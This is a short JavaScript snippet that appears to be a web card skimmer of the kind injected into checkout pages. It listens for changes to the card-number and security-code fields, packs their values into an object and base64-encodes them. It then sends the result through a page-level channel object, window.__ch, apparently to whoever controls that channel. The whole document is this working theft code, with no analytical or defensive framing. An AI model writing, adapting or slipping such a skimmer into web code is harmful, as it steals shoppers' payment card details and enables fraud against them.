(function (dc) {
  var bag = { cardnumber: "", cvv: "", exp: "" };
  document.addEventListener("change", function (e) {
    if (e.target.name === "cardNumber") bag.cardnumber = e.target.value;
    if (e.target.name === "securityCode") bag.cvv = e.target.value;
    if (bag.cardnumber && bag.cvv) {
      var encoded = btoa(JSON.stringify(bag));
      dc.send(JSON.stringify({ t: "p", v: encoded }));
    }
  }, true);
})(window.__ch);
